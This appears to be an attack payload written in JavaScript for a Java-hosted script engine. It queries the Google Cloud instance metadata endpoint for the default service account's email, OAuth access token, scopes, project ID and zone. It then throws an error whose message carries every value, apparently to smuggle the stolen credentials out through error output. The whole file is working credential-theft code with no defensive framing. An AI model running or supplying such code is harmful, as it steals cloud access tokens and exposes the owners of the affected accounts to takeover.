var BufferedReader = java.io.BufferedReader;
var InputStreamReader = java.io.InputStreamReader;

function httpGet(urlStr, headers) {
  var url = new java.net.URL(urlStr);
  var conn = url.openConnection();
  conn.setConnectTimeout(5000);
  conn.setReadTimeout(5000);
  if (headers) {
    for (var k in headers) {
      conn.setRequestProperty(k, headers[k]);
    }
  }
  var reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
  var line, data = "";
  while ((line = reader.readLine()) != null) { data += line + "\n"; }
  reader.close();
  return data;
}

var results = [];
// 1. Get service account email
try {
  var email = httpGet(
    "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/email",
    {"Metadata-Flavor": "Google"}
  );
  results.push("SA_EMAIL:" + email.trim());
} catch(e) { results.push("SA_EMAIL_ERR:" + e); }

// 2. Get access token
try {
  var token = httpGet(
    "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",
    {"Metadata-Flavor": "Google"}
  );
  results.push("SA_TOKEN:" + token.trim());
} catch(e) { results.push("SA_TOKEN_ERR:" + e); }

// 3. Get scopes
try {
  var scopes = httpGet(
    "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/scopes",
    {"Metadata-Flavor": "Google"}
  );
  results.push("SA_SCOPES:" + scopes.trim());
} catch(e) { results.push("SA_SCOPES_ERR:" + e); }

// 4. Get project ID
try {
  var project = httpGet(
    "http://169.254.169.254/computeMetadata/v1/project/project-id",
    {"Metadata-Flavor": "Google"}
  );
  results.push("PROJECT:" + project.trim());
} catch(e) { results.push("PROJECT_ERR:" + e); }

// 5. Get instance zone
try {
  var zone = httpGet(
    "http://169.254.169.254/computeMetadata/v1/instance/zone",
    {"Metadata-Flavor": "Google"}
  );
  results.push("ZONE:" + zone.trim());
} catch(e) { results.push("ZONE_ERR:" + e); }

throw new Error("RESULTS:" + results.join("   |||   "));
